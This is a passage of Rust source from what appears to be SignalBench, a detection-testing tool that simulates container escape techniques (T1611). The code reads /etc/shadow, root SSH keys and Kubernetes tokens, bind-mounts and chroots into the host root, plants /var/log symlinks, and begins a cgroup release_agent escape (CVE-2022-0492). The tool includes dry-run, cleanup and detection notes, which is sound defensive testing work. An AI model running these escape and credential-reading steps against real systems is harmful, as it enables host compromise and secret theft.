                        findings.push("[EXEC] findmnt --all - SUCCESS".to_string());
                        let findmnt_file = format!("{}/findmnt_output.txt", output_dir);
                        if let Ok(mut f) = private_file(&findmnt_file) {
                            let _ = f.write_all(output.stdout.as_slice());
                            artefacts.push(findmnt_file);
                        }
                    }
                }
                Err(e) => {
                    findings.push(format!("[EXEC] findmnt --all - ERROR: {}", e));
                }
            }

            // 2. df -h - Disk space usage
            info!("[T1611-MOUNT] Executing: df -h");
            let df_output = Command::new("df").args(["-h"]).output().await;

            match df_output {
                Ok(output) => {
                    if output.status.success() {
                        findings.push("[EXEC] df -h - SUCCESS".to_string());
                        let df_file = format!("{}/df_output.txt", output_dir);
                        if let Ok(mut f) = private_file(&df_file) {
                            let _ = f.write_all(output.stdout.as_slice());
                            artefacts.push(df_file);
                        }
                    }
                }
                Err(e) => {
                    findings.push(format!("[EXEC] df -h - ERROR: {}", e));
                }
            }

            // 3. mount - Show all mounts
            info!("[T1611-MOUNT] Executing: mount");
            let mount_output = Command::new("mount").output().await;

            match mount_output {
                Ok(output) => {
                    if output.status.success() {
                        findings.push("[EXEC] mount - SUCCESS".to_string());
                        let mount_file = format!("{}/mount_output.txt", output_dir);
                        if let Ok(mut f) = private_file(&mount_file) {
                            let _ = f.write_all(output.stdout.as_slice());
                            artefacts.push(mount_file);
                        }
                    }
                }
                Err(e) => {
                    findings.push(format!("[EXEC] mount - ERROR: {}", e));
                }
            }

            // Enumerate mount points programmatically
            let mounts = enumerate_mounts_with_prefix("T1611-MOUNT");
            debug!("[T1611-MOUNT] Found {} mount points", mounts.len());

            // Analyse each mount
            for mount in &mounts {
                if is_sensitive_mount(mount) {
                    let finding = format!(
                        "[WARNING] Sensitive mount: {} -> {} ({})",
                        mount.source, mount.target, mount.fstype
                    );
                    findings.push(finding.clone());
                    sensitive_mounts.push(mount.clone());
                    info!("[T1611-MOUNT] {}", finding);

                    if !mount.options.contains("ro") {
                        findings.push(format!("  [CRITICAL] Mount is writable: {}", mount.target));
                    }
                }
            }

            // Check for host root mount
            let root_mount = mounts
                .iter()
                .find(|m| m.target == "/" && m.source.starts_with("/dev/"));
            if let Some(mount) = root_mount {
                if mount.source.contains("sda")
                    || mount.source.contains("xvda")
                    || mount.source.contains("nvme")
                {
                    findings.push(format!(
                        "[CRITICAL] Host root filesystem appears mounted: {} -> /",
                        mount.source
                    ));
                }
            }

            // Execute cat commands on sensitive files
            if test_read {
                let sensitive_files = [
                    ("/etc/shadow", "Password hashes"),
                    ("/etc/passwd", "User accounts"),
                    ("/etc/sudoers", "Sudo configuration"),
                    ("/root/.ssh/id_rsa", "SSH private key"),
                    ("/root/.bash_history", "Root command history"),
                    ("/etc/ssh/sshd_config", "SSH server config"),
                    (
                        "/var/run/secrets/kubernetes.io/serviceaccount/token",
                        "K8s token",
                    ),
                ];

                for (file, desc) in &sensitive_files {
                    info!("[T1611-MOUNT] Executing: cat {}", file);
                    let cat_output = Command::new("cat").args([*file]).output().await;

                    match cat_output {
                        Ok(output) => {
                            let stderr = String::from_utf8_lossy(&output.stderr);
                            if output.status.success() {
                                let content_len = output.stdout.len();
                                findings.push(format!(
                                    "[CRITICAL] cat {} - SUCCESS ({} bytes, {})",
                                    file, content_len, desc
                                ));

                                // Save to output
                                let safe_name = file.replace("/", "_");
                                let cat_file = format!("{}/cat{}.txt", output_dir, safe_name);
                                if let Ok(mut f) = private_file(&cat_file) {
                                    let _ = f.write_all(output.stdout.as_slice());
                                    artefacts.push(cat_file);
                                }
                            } else {
                                findings.push(format!(
                                    "[EXEC] cat {} - BLOCKED: {}",
                                    file,
                                    stderr.trim()
                                ));
                            }
                        }
                        Err(e) => {
                            findings.push(format!("[EXEC] cat {} - ERROR: {}", file, e));
                        }
                    }
                }

                // ls -la on sensitive directories
                let sensitive_dirs = ["/root", "/etc/ssh", "/var/run/secrets", "/home"];
                for dir in &sensitive_dirs {
                    info!("[T1611-MOUNT] Executing: ls -la {}", dir);
                    let ls_output = Command::new("ls").args(["-la", *dir]).output().await;

                    if let Ok(output) = ls_output {
                        if output.status.success() {
                            findings.push(format!("[EXEC] ls -la {} - SUCCESS", dir));
                            let safe_name = dir.replace("/", "_");
                            let ls_file = format!("{}/ls{}.txt", output_dir, safe_name);
                            if let Ok(mut f) = private_file(&ls_file) {
                                let _ = f.write_all(output.stdout.as_slice());
                                artefacts.push(ls_file);
                            }
                        }
                    }
                }
            }

            // Attempt write operations
            if test_write {
                let test_file = "/tmp/signalbench_mount_test";

                // Try touch on various paths
                let write_paths = [
                    "/etc/signalbench_test",
                    "/root/signalbench_test",
                    "/var/signalbench_test",
                    test_file,
                ];

                for path in &write_paths {
                    info!("[T1611-MOUNT] Executing: touch {}", path);
                    let (_, finding) = touch_test(path).await;
                    findings.push(finding);
                }

                // Attempt mount --bind
                let bind_target = format!("{}/bind_test", output_dir);
                let _ = fs::create_dir_all(&bind_target);

                info!("[T1611-MOUNT] Executing: mount --bind / {}", bind_target);
                let bind_output = Command::new("mount")
                    .args(["--bind", "/", &bind_target])
                    .output()
                    .await;

                let mut bind_succeeded = false;
                match bind_output {
                    Ok(output) => {
                        if output.status.success() {
                            findings.push(format!(
                                "[CRITICAL] mount --bind / {} - SUCCESS",
                                bind_target
                            ));
                            bind_succeeded = true;
                            // Try to read from bind mount
                            if let Ok(ls) = Command::new("ls")
                                .args(["-la", &bind_target])
                                .output()
                                .await
                            {
                                if ls.status.success() {
                                    findings.push(
                                        "[ESCAPE] Host root accessible via bind mount!".to_string(),
                                    );
                                }
                            }
                        } else {
                            findings.push("[EXEC] mount --bind / - BLOCKED".to_string());
                        }
                    }
                    Err(e) => {
                        findings.push(format!("[EXEC] mount --bind / - ERROR: {}", e));
                    }
                }

                // If bind mount succeeded, create a marker file on the host via chroot
                let host_marker_path: &str = "/tmp/signalbench_mount_escape_marker";
                if bind_succeeded {
                    info!("[T1611-MOUNT] Creating host marker file via chroot into bind mount");
                    let marker_cmd = marker_script(host_marker_path, "SignalBench T1611-MOUNT escape marker");
                    let chroot_marker = Command::new("chroot")
                        .env("PATH", OTHER_ROOT_PATH)
                        .args([&bind_target, "sh", "-c", &marker_cmd])
                        .output()
                        .await;

                    match chroot_marker {
                        Ok(output) => {
                            if output.status.success() {
                                findings.push(format!(
                                    "[ESCAPE] Host marker file created via chroot: {}",
                                    host_marker_path
                                ));
                                findings.push(
                                    "[ESCAPE] Container escape to host filesystem CONFIRMED!"
                                        .to_string(),
                                );
                                // Track the marker path for cleanup (relative to bind mount)
                                artefacts
                                    .push(format!("chroot:{}:{}", bind_target, host_marker_path));
                                info!("[T1611-MOUNT] [CRITICAL] Marker file created on host via chroot");
                            } else {
                                let stderr = String::from_utf8_lossy(&output.stderr);
                                findings.push(format!(
                                    "[EXEC] chroot marker creation - BLOCKED: {}",
                                    stderr.trim()
                                ));
                            }
                        }
                        Err(e) => {
                            findings.push(format!("[EXEC] chroot marker creation - ERROR: {}", e));
                        }
                    }

                    // Post-escape host access verification:
                    // Read /etc/machine-id from inside the chroot and compare
                    // it to the container's own /etc/machine-id (read
                    // directly). The machine-id is a per-installation
                    // identifier; if the chroot's value differs from the
                    // container's, the chroot must have landed on a
                    // genuinely different filesystem (the host root). Equal
                    // values mean we chrooted into our own root and there is
                    // no proof of host access. This is host-discriminating
                    // in a way that `uname -a` is not.
                    let container_machine_id =
                        std::fs::read_to_string("/etc/machine-id").unwrap_or_default();
                    let container_id_trim = container_machine_id.trim().to_string();
                    info!(
                        "[T1611-MOUNT] Verifying host execution via chroot {} cat /etc/machine-id (compare against container machine-id)",
                        bind_target
                    );
                    let id_check = {
                        let cid = container_id_trim.clone();
                        verify_command(
                            "T1611-MOUNT",
                            "chroot",
                            &[&bind_target, "/bin/cat", "/etc/machine-id"],
                            10_000,
                            move |stdout| {
                                let chroot_id = stdout.trim();
                                !chroot_id.is_empty()
                                    && !cid.is_empty()
                                    && chroot_id != cid
                            },
                        )
                        .await
                    };
                    log_verification(
                        "T1611-MOUNT",
                        &id_check,
                        if_escaped("T1611-MOUNT", "Host filesystem access"),
                    );
                    if id_check.verified {
                        findings.push(format!(
                            "[VERIFIED] chroot {} /etc/machine-id differs from container (host root reached): {}",
                            bind_target, id_check.evidence
                        ));
                    } else {
                        findings.push(format!(
                            "[UNVERIFIED] chroot {} /etc/machine-id check did not prove host access (container machine-id='{}'): {}",
                            bind_target, container_id_trim, id_check.evidence
                        ));
                    }

                    // Cleanup: unmount bind mount, and check it (val110 PKC-07:
                    // a bind of / left under the output dir was deleted
                    // through by the next cleanup's remove_dir_all)
                    if let Err(e) = unmount_checked("[T1611-MOUNT]", &bind_target).await {
                        warn!("[T1611-MOUNT] {e}");
                        findings.push(format!("[WARNING] {e}"));
                    }
                }

                // Also try chroot escape if /host mount exists (common Docker pattern)
                let host_root = Path::new("/host").exists().then(|| trusted_root("/host"));
                if let Some(Err(e)) = &host_root {
                    findings.push(format!(
                        "[INFO] /host is there but not used: root would run what another user put in it ({e})"
                    ));
                }
                if let Some(Ok(())) = host_root {
                    info!("[T1611-MOUNT] Found /host mount - attempting chroot escape");
                    findings.push(
                        "[WARNING] /host mount detected - common Docker host mount pattern"
                            .to_string(),
                    );

                    let marker_cmd =
                        marker_script(host_marker_path, "SignalBench T1611-MOUNT escape marker via /host");
                    let host_chroot = Command::new("chroot")
                        .env("PATH", OTHER_ROOT_PATH)
                        .args(["/host", "sh", "-c", &marker_cmd])
                        .output()
                        .await;

                    match host_chroot {
                        Ok(output) => {
                            if output.status.success() {
                                findings.push(format!(
                                    "[ESCAPE] Host marker file created via /host chroot: {}",
                                    host_marker_path
                                ));
                                findings.push(
                                    "[ESCAPE] Container escape via /host mount CONFIRMED!"
                                        .to_string(),
                                );
                                artefacts.push(format!("chroot:/host:{}", host_marker_path));
                                info!("[T1611-MOUNT] [CRITICAL] Marker file created on host via /host chroot");
                            } else {
                                let stderr = String::from_utf8_lossy(&output.stderr);
                                findings.push(format!(
                                    "[EXEC] /host chroot marker - BLOCKED: {}",
                                    stderr.trim()
                                ));
                            }
                        }
                        Err(e) => {
                            findings.push(format!("[EXEC] /host chroot marker - ERROR: {}", e));
                        }
                    }

                    // Post-escape host access verification:
                    // As above, compare /etc/machine-id read through the
                    // /host chroot to the container's own /etc/machine-id.
                    // Different values prove the chroot resolved to a
                    // genuinely separate filesystem.
                    let container_machine_id =
                        std::fs::read_to_string("/etc/machine-id").unwrap_or_default();
                    let container_id_trim = container_machine_id.trim().to_string();
                    info!(
                        "[T1611-MOUNT] Verifying host execution via chroot /host cat /etc/machine-id (compare against container machine-id)"
                    );
                    let id_check = {
                        let cid = container_id_trim.clone();
                        verify_command(
                            "T1611-MOUNT",
                            "chroot",
                            &["/host", "/bin/cat", "/etc/machine-id"],
                            10_000,
                            move |stdout| {
                                let chroot_id = stdout.trim();
                                !chroot_id.is_empty()
                                    && !cid.is_empty()
                                    && chroot_id != cid
                            },
                        )
                        .await
                    };
                    log_verification(
                        "T1611-MOUNT",
                        &id_check,
                        if_escaped("T1611-MOUNT", "Host filesystem access"),
                    );
                    if id_check.verified {
                        findings.push(format!(
                            "[VERIFIED] chroot /host /etc/machine-id differs from container (host root reached): {}",
                            id_check.evidence
                        ));
                    } else {
                        findings.push(format!(
                            "[UNVERIFIED] chroot /host /etc/machine-id check did not prove host access (container machine-id='{}'): {}",
                            container_id_trim, id_check.evidence
                        ));
                    }
                }
            }

            // Check for Docker socket via mount
            for mount in &mounts {
                if mount.target.contains("docker.sock") || mount.source.contains("docker.sock") {
                    findings.push(format!(
                        "[CRITICAL] Docker socket mounted: {} -> {}",
                        mount.source, mount.target
                    ));
                }
            }

            // =========================================================
            // Kubernetes /var/log symlink attack (Unit42 technique)
            // In K8s environments with hostPath logs, symlinking /var/log
            // entries can expose host filesystem to privileged log readers
            // =========================================================

            info!("[T1611-MOUNT] Executing: Kubernetes /var/log symlink attack");

            let k8s_log_dir = "/var/log";

            // Check if /var/log is writable (common in K8s pods with hostPath: /var/log)
            let (writable, finding) = touch_test(&format!("{k8s_log_dir}/signalbench_write_test")).await;
            if writable {
                findings.push(
                    "[WARNING] /var/log is writable - K8s symlink attack possible".to_string(),
                );
                info!("[T1611-MOUNT] /var/log is writable - attempting symlink attack");

                // The actual attack: a log reader running as root follows these
                for (target, name) in [
                    ("/", "signalbench_k8s_escape"),
                    ("/etc/shadow", "signalbench_k8s_shadow"),
                    ("/root", "signalbench_k8s_root"),
                    ("/var/run/secrets", "signalbench_k8s_secrets"),
                ] {
                    let link = format!("{k8s_log_dir}/{name}");
                    info!("[T1611-MOUNT] Executing: ln -s {} {}", target, link);
                    findings.push(attempt_symlink(target, &link).await);
                }
            } else {
                findings.push(format!(
                    "[SAFE] /var/log is not writable - K8s symlink attack not possible ({finding})"
                ));
            }

            // Also check for existing suspicious symlinks in /var/log (indicator of previous attack)
            info!("[T1611-MOUNT] Scanning /var/log for suspicious symlinks");
            let find_symlinks = Command::new("find")
                .args([k8s_log_dir, "-type", "l", "-maxdepth", "1"])
                .output()
                .await;

            if let Ok(output) = find_symlinks {
                if output.status.success() {
                    let symlinks = String::from_utf8_lossy(&output.stdout);
                    for symlink in symlinks.lines() {
                        if !symlink.is_empty() && !symlink.contains("signalbench") {
                            // Check where each symlink points
                            if let Ok(readlink) =
                                Command::new("readlink").args([symlink]).output().await
                            {
                                if readlink.status.success() {
                                    let target = String::from_utf8_lossy(&readlink.stdout);
                                    let target = target.trim();
                                    // Flag if symlink points outside /var/log
                                    if !target.starts_with("/var/log") && !target.is_empty() {
                                        findings.push(format!(
                                            "[WARNING] Suspicious symlink in /var/log: {} -> {}",
                                            symlink, target
                                        ));
                                    }
                                }
                            }
                        }
                    }
                }
            }

            // Write mount dump
            let mounts_file = format!("{}/mounts.txt", output_dir);
            if let Ok(mut f) = private_file(&mounts_file) {
                let mut mounts_dump = String::from("Mount Points\n");
                mounts_dump.push_str(&"=".repeat(50));
                mounts_dump.push('\n');
                for mount in &mounts {
                    mounts_dump.push_str(&format!(
                        "{} -> {} ({}) [{}]\n",
                        mount.source, mount.target, mount.fstype, mount.options
                    ));
                }
                let _ = f.write_all(mounts_dump.as_bytes());
                artefacts.push(mounts_file);
            }

            // Write findings report
            let report_file = format!("{}/mount_escape_report.txt", output_dir);
            if let Ok(mut f) = private_file(&report_file) {
                let container_env = detect_container_environment_with_prefix("T1611-MOUNT");
                let report = format!(
                    "SignalBench T1611-MOUNT - Sensitive Mount Escape Report\n{}\n\nContainer Environment:\n  Is Container: {}\n  Runtime: {:?}\n\nTotal Mounts: {}\nSensitive Mounts: {}\n\nFindings:\n{}\n",
                    "=".repeat(55),
                    container_env.is_container,
                    container_env.runtime,
                    mounts.len(),
                    sensitive_mounts.len(),
                    findings.join("\n")
                );
                let _ = f.write_all(report.as_bytes());
                artefacts.push(report_file);
            }

            let escape_possible = !sensitive_mounts.is_empty();
            let message = if escape_possible {
                format!(
                    "Sensitive mount escape vectors detected: {} dangerous mounts found",
                    sensitive_mounts.len()
                )
            } else {
                "No sensitive mount escape vectors detected - mounts appear properly isolated"
                    .to_string()
            };
            let message = host_qualified_verdict(
                detect_container_environment_with_prefix("T1611-MOUNT").is_container,
                message,
            );

            info!("[T1611-MOUNT] Technique complete: {}", message);

            Ok(SimulationResult {
                technique_id: self.info().id,
                success: true,
                message,
                artifacts: artefacts,
                cleanup_required: true,
            })
        })
    }

    fn cleanup<'a>(&'a self, artefacts: &'a [String]) -> CleanupFuture<'a> {
        Box::pin(async move {
            debug!(
                "[T1611-MOUNT] Starting cleanup of {} artefacts",
                artefacts.len()
            );

            let mut errors: Vec<String> = Vec::new();
            // Pass 1: the chroot marker, while the output dir (and its
            // bind_test) still exist (val110 PKC-17: the marker step ran
            // after the dir was deleted, recreated bind_test, re-bound / onto
            // it and left it behind).  Pass 2: files and directories.
            for artefact in artefacts.iter().filter(|a| a.starts_with("chroot:")) {
                // Format: "chroot:<root>:<path>"
                let parts: Vec<&str> = artefact.splitn(3, ':').collect();
                let [_, chroot_root, marker_path] = parts[..] else {
                    continue;
                };
                debug!(
                    "[T1611-MOUNT] Removing host marker file via chroot to {}",
                    chroot_root
                );

                // Re-bind / onto the chroot root (it is not /host),
                // remembering whether this created the directory.
                let need_remount = chroot_root != "/host";
                let mut created_root = false;
                if need_remount {
                    if !Path::new(chroot_root).exists() {
                        created_root = fs::create_dir(chroot_root).is_ok();
                    }
                    let _ = Command::new("mount")
                        .args(["--bind", "/", chroot_root])
                        .output()
                        .await;
                }

                if let Err(e) =
                    remove_host_marker("[T1611-MOUNT]", &["chroot", chroot_root], marker_path).await
                {
                    warn!("[T1611-MOUNT] {e}");
                    errors.push(e);
                }

                // Unmount if we remounted, and check it
                if need_remount {
                    match unmount_checked("[T1611-MOUNT]", chroot_root).await {
                        Ok(()) => {
                            if created_root {
                                let _ = fs::remove_dir(chroot_root);
                            }
                        }
                        Err(e) => {
                            warn!("[T1611-MOUNT] {e}");
                            errors.push(e);
                        }
                    }
                }
            }

            let files: Vec<&String> = artefacts.iter().filter(|a| !a.starts_with("chroot:")).collect();
            if let Err(e) = remove_artifacts(&files) {
                errors.push(e);
            }

            if !errors.is_empty() {
                return Err(format!("[T1611-MOUNT] Cleanup incomplete: {}", errors.join("; ")));
            }
            info!("[T1611-MOUNT] Cleanup complete");
            Ok(())
        })
    }
}

// =============================================================================
// T1611-CGROUP: cgroup Release Agent Escape
// =============================================================================

pub struct CgroupReleaseAgentEscape {}

#[async_trait]
impl AttackTechnique for CgroupReleaseAgentEscape {
    fn info(&self) -> Technique {
        Technique {
            id: "T1611-CGROUP".to_string(),
            name: "cgroup Release Agent Escape".to_string(),
            description: "Container escape via cgroup release_agent mechanism (CVE-2022-0492). Runs mount -t cgroup, mkdir cgroup directories, echo to notify_on_release and release_agent files, cat /proc/self/cgroup, ls -la on cgroup paths. Attempts to create cgroups and set release agents. All operations are safe and reversible.".to_string(),
            category: "privilege_escalation".to_string(),
            parameters: vec![
                TechniqueParameter {
                    name: "output_dir".to_string(),
                    description: "Directory for cgroup escape simulation output".to_string(),
                    required: false,
                    default: Some("/tmp/signalbench_cgroup_escape".to_string()),
                },
                TechniqueParameter {
                    name: "simulate_payload".to_string(),
                    description: "Create simulated payload script (not executed)".to_string(),
                    required: false,
                    default: Some("true".to_string()),
                },
                TechniqueParameter {
                    name: "attempt_cgroup_mount".to_string(),
                    description: "Attempt to mount cgroup filesystem".to_string(),
                    required: false,
                    default: Some("true".to_string()),
                },
            ],
            detection: "Monitor for: mount -t cgroup commands, mkdir in cgroup paths, echo to notify_on_release and release_agent, cat /proc/self/cgroup, cgroup namespace operations. Alert on CVE-2022-0492 patterns.".to_string(),
            cleanup_support: true,
            platforms: vec!["Linux".to_string()],
            permissions: vec!["root".to_string()],
            voltron_only: false,
            matrix: Matrix::Enterprise,
        }
    }

    fn execute<'a>(&'a self, config: &'a TechniqueConfig, dry_run: bool) -> ExecuteFuture<'a> {
        Box::pin(async move {
            let output_dir = config
                .parameters
                .get("output_dir")
                .cloned()
                .unwrap_or_else(|| "/tmp/signalbench_cgroup_escape".to_string());

            let simulate_payload = config
                .parameters
                .get("simulate_payload")
                .map(|v| v.to_lowercase() == "true")
                .unwrap_or(true);

            debug!("[T1611-CGROUP] Starting cgroup Release Agent Escape technique");
            debug!("[T1611-CGROUP] Output directory: {}", output_dir);
            debug!("[T1611-CGROUP] Simulate payload: {}", simulate_payload);

            let mut artefacts = Vec::new();
            let mut findings = Vec::new();

            // Check capabilities
            let caps = parse_capabilities_with_prefix("T1611-CGROUP");
            let has_sys_admin = has_capability(&caps, CAP_SYS_ADMIN);

            debug!("[T1611-CGROUP] CAP_SYS_ADMIN present: {}", has_sys_admin);

            let attempt_cgroup_mount = config
                .parameters
                .get("attempt_cgroup_mount")
                .map(|v| v.to_lowercase() == "true")
                .unwrap_or(true);

            if dry_run {
                info!("[DRY RUN] Would perform cgroup Release Agent Escape:");
                info!("[DRY RUN] - Execute: cat /proc/self/cgroup");
                info!("[DRY RUN] - Execute: ls -la /sys/fs/cgroup");
                info!("[DRY RUN] - Execute: findmnt -t cgroup,cgroup2");
                if attempt_cgroup_mount {
                    info!("[DRY RUN] - Execute: mount -t cgroup -o rdma cgroup /tmp/cgrp");
                    info!("[DRY RUN] - Execute: mkdir /tmp/cgrp/x");
                    info!("[DRY RUN] - Execute: echo 1 > /tmp/cgrp/x/notify_on_release");
                    info!("[DRY RUN] - Execute: echo /path/payload > /tmp/cgrp/release_agent");
                    info!(
                        "[DRY RUN] - Would verify host access via: poll for marker '/tmp/signalbench_cgroup_escape_marker' (10s timeout, 500ms interval) after triggering release_agent"
                    );
                }
                if simulate_payload {
                    info!("[DRY RUN] - Create simulated escape payload script");
                }
                info!("[DRY RUN] - Write findings to: {}", output_dir);

                return Ok(SimulationResult {
                    technique_id: self.info().id,
                    success: true,
                    message: "DRY RUN: Would perform cgroup release agent escape".to_string(),
                    artifacts: vec![output_dir],
                    cleanup_required: false,
                });
            }

            // Create output directory
            debug!("[T1611-CGROUP] Creating output directory");
            let output_dir = private_output_dir("[T1611-CGROUP]", &output_dir)?;
            artefacts.push(output_dir.clone());

            // Check CAP_SYS_ADMIN
            if has_sys_admin {
                findings.push(
                    "[CRITICAL] CAP_SYS_ADMIN present - cgroup escape potentially possible"
                        .to_string(),
                );
                info!("[T1611-CGROUP] CAP_SYS_ADMIN capability detected");
            } else {
                findings.push(
                    "[SAFE] CAP_SYS_ADMIN not present - cgroup escape not possible".to_string(),
                );
                debug!("[T1611-CGROUP] No CAP_SYS_ADMIN - escape not feasible");
            }

            // =========================================================
            // Execute commands for telemetry
            // =========================================================

            // =========================================================
            // Unit42 Step: Query /etc/mtab to find host overlay path
            // This is a key detection indicator from the Unit42 research
            // "The absolute path of the root directory can be obtained
            // by querying the /etc/mtab file from within the container"
            // =========================================================

            let mut host_overlay_path: Option<String> = None;

            info!("[T1611-CGROUP] Executing: cat /etc/mtab (Unit42 host path discovery)");
            let mtab_output = Command::new("cat").args(["/etc/mtab"]).output().await;

            match mtab_output {
                Ok(output) => {
                    if output.status.success() {
                        let mtab_content = String::from_utf8_lossy(&output.stdout);
                        findings.push(
                            "[EXEC] cat /etc/mtab - SUCCESS (host path discovery)".to_string(),
                        );

                        // Save mtab content for analysis
                        let mtab_file = format!("{}/etc_mtab.txt", output_dir);
                        if let Ok(mut f) = private_file(&mtab_file) {
                            let _ = f.write_all(output.stdout.as_slice());
                            artefacts.push(mtab_file);
                        }

                        // Parse overlay mount to find host path (e.g., overlay on / type overlay (...,upperdir=/var/lib/docker/overlay2/xxx/diff,...))
                        for line in mtab_content.lines() {
                            debug!("[T1611-CGROUP] mtab line: {}", line);

                            if line.contains("overlay") && line.contains("upperdir=") {
                                // Extract upperdir path
                                if let Some(upperdir_start) = line.find("upperdir=") {
                                    let path_start = upperdir_start + 9;
                                    let rest = &line[path_start..];
                                    if let Some(path_end) =
                                        rest.find(',').or_else(|| rest.find(')'))
                                    {
                                        let upperdir = &rest[..path_end];
                                        host_overlay_path = Some(upperdir.to_string());
                                        findings.push(format!(
                                            "[CRITICAL] Host overlay upperdir found: {}",
                                            upperdir
                                        ));
                                        info!("[T1611-CGROUP] [CRITICAL] Discovered host path from /etc/mtab: {}", upperdir);
                                    }
                                }
                            }

                            // Also look for workdir as alternative
                            if host_overlay_path.is_none() && line.contains("workdir=") {
                                if let Some(workdir_start) = line.find("workdir=") {
                                    let path_start = workdir_start + 8;
                                    let rest = &line[path_start..];
                                    if let Some(path_end) =
                                        rest.find(',').or_else(|| rest.find(')'))
                                    {
                                        let workdir = &rest[..path_end];
                                        // workdir is typically /var/lib/docker/overlay2/xxx/work
                                        // Convert to diff directory
                                        let diff_path = workdir.replace("/work", "/diff");
                                        host_overlay_path = Some(diff_path.clone());
                                        findings.push(format!(
                                            "[CRITICAL] Host overlay workdir found: {} -> {}",
                                            workdir, diff_path
                                        ));
                                        info!("[T1611-CGROUP] [CRITICAL] Discovered host path from workdir: {}", diff_path);
                                    }
                                }
                            }
                        }

                        if host_overlay_path.is_none() {
                            findings.push("[INFO] No overlay mount found in /etc/mtab - may not be in container or using different storage driver".to_string());
                        }
                    }
                }
                Err(e) => {
                    findings.push(format!("[EXEC] cat /etc/mtab - ERROR: {}", e));
                }
            }

            // Also check /proc/self/mountinfo for more detailed mount information
            info!("[T1611-CGROUP] Executing: cat /proc/self/mountinfo (alternative host path discovery)");
            let mountinfo_output = Command::new("cat")
                .args(["/proc/self/mountinfo"])
                .output()
                .await;

            match mountinfo_output {
                Ok(output) => {
                    if output.status.success() {
                        let mountinfo_content = String::from_utf8_lossy(&output.stdout);
                        findings.push("[EXEC] cat /proc/self/mountinfo - SUCCESS".to_string());

                        // Save mountinfo content
                        let mountinfo_file = format!("{}/proc_mountinfo.txt", output_dir);
                        if let Ok(mut f) = private_file(&mountinfo_file) {
                            let _ = f.write_all(output.stdout.as_slice());
                            artefacts.push(mountinfo_file);
                        }

                        // Look for root mount with overlay
                        for line in mountinfo_content.lines() {
                            if line.contains(" / ") && line.contains("overlay") {
                                findings.push(format!(
                                    "[INFO] Root overlay mount: {}",
                                    head(line, 100)
                                ));
                                debug!("[T1611-CGROUP] Root overlay mount found in mountinfo");
                            }
                        }
                    }
                }
                Err(e) => {
                    findings.push(format!("[EXEC] cat /proc/self/mountinfo - ERROR: {}", e));
                }
            }

            // 1. cat /proc/self/cgroup - Show current cgroup membership
            info!("[T1611-CGROUP] Executing: cat /proc/self/cgroup");
            let cgroup_output = Command::new("cat")
                .args(["/proc/self/cgroup"])
                .output()
                .await;

            match cgroup_output {
                Ok(output) => {
                    if output.status.success() {
                        findings.push("[EXEC] cat /proc/self/cgroup - SUCCESS".to_string());
                        let cgroup_file = format!("{}/self_cgroup.txt", output_dir);
                        if let Ok(mut f) = private_file(&cgroup_file) {
                            let _ = f.write_all(output.stdout.as_slice());
                            artefacts.push(cgroup_file);
                        }
                    }
                }
                Err(e) => {
                    findings.push(format!("[EXEC] cat /proc/self/cgroup - ERROR: {}", e));
                }
            }

            // 2. ls -la /sys/fs/cgroup - List cgroup hierarchy
            info!("[T1611-CGROUP] Executing: ls -la /sys/fs/cgroup");
            let ls_cgroup = Command::new("ls")
                .args(["-la", "/sys/fs/cgroup"])
                .output()
                .await;

            match ls_cgroup {
                Ok(output) => {
                    if output.status.success() {
                        findings.push("[EXEC] ls -la /sys/fs/cgroup - SUCCESS".to_string());
                        let ls_file = format!("{}/cgroup_listing.txt", output_dir);
                        if let Ok(mut f) = private_file(&ls_file) {
                            let _ = f.write_all(output.stdout.as_slice());
                            artefacts.push(ls_file);
                        }
                    }
                }
                Err(e) => {
                    findings.push(format!("[EXEC] ls -la /sys/fs/cgroup - ERROR: {}", e));
                }
            }

            // 3. findmnt -t cgroup,cgroup2 - Find cgroup mounts
            info!("[T1611-CGROUP] Executing: findmnt -t cgroup,cgroup2");
            let findmnt_output = Command::new("findmnt")
                .args(["-t", "cgroup,cgroup2"])
                .output()
                .await;

            match findmnt_output {
                Ok(output) => {
                    if output.status.success() {
                        findings.push("[EXEC] findmnt -t cgroup,cgroup2 - SUCCESS".to_string());
                        let findmnt_file = format!("{}/cgroup_mounts.txt", output_dir);
                        if let Ok(mut f) = private_file(&findmnt_file) {
                            let _ = f.write_all(output.stdout.as_slice());
                            artefacts.push(findmnt_file);
                        }
                    }
                }
                Err(e) => {
                    findings.push(format!("[EXEC] findmnt cgroup - ERROR: {}", e));
                }
            }

            // Track whether the post-escape host access verification (the
            // poll_for_path on the release_agent marker) actually ran. If the
            // technique never reached the trigger phase (CAP_SYS_ADMIN
            // missing, mount blocked, attempt_cgroup_mount=false, etc.) we
            // still emit an explicit [UNVERIFIED] line so every run carries a
            // verification marker.
            let mut cgroup_verification_emitted = false;

            // Attempt cgroup operations
            if attempt_cgroup_mount {
                let cgroup_test_dir = format!("{}/cgrp", output_dir);
                let cgroup_test_subdir = format!("{}/x", cgroup_test_dir);

                // 4. mkdir cgroup test directory
                let _ = fs::create_dir_all(&cgroup_test_dir);
                let cgroups_before = fs::read_to_string("/proc/cgroups").unwrap_or_default();
                let rdma_hierarchy_before = cgroup_v1_hierarchy(&cgroups_before, "rdma");
                // cleanup fails while a controller is not back where it was
                for controller in ["rdma", "memory"] {
                    if let Some(h) = cgroup_v1_hierarchy(&cgroups_before, controller) {
                        artefacts.push(format!("cgroup_v1:{controller}:{h}"));
                    }
                }

                // 5. mount -t cgroup -o rdma cgroup
                info!(
                    "[T1611-CGROUP] Executing: mount -t cgroup -o rdma cgroup {}",
                    cgroup_test_dir
                );
                let mount_cgroup = Command::new("mount")
                    .args(["-t", "cgroup", "-o", "rdma", "cgroup", &cgroup_test_dir])
                    .output()
                    .await;

                match mount_cgroup {
                    Ok(output) => {
                        let stderr = String::from_utf8_lossy(&output.stderr);
                        if output.status.success() {
                            findings.push(
                                "[CRITICAL] mount -t cgroup - SUCCESS (cgroup mounted!)"
                                    .to_string(),
                            );
                            artefacts.push(cgroup_test_dir.clone());

                            // 6. mkdir cgroup/x - Create cgroup
                            // New, or not used: where the host has this
                            // hierarchy mounted already it is the same one, and
                            // a cgroup x in it is someone's
                            info!("[T1611-CGROUP] Executing: mkdir {}", cgroup_test_subdir);
                            let child_made = fs::create_dir(&cgroup_test_subdir).is_ok();
                            if !child_made {
                                findings.push(format!("[EXEC] mkdir {cgroup_test_subdir} - BLOCKED"));
                            }

                            // 7. echo 1 > notify_on_release
                            let notify_path = format!("{}/notify_on_release", cgroup_test_subdir);
                            info!("[T1611-CGROUP] Executing: echo 1 > {}", notify_path);
                            let notify_result = if child_made {
                                Command::new("bash")
                                    .args(["-c", &echo_line("1", &notify_path)])
                                    .output()
                                    .await
                            } else {
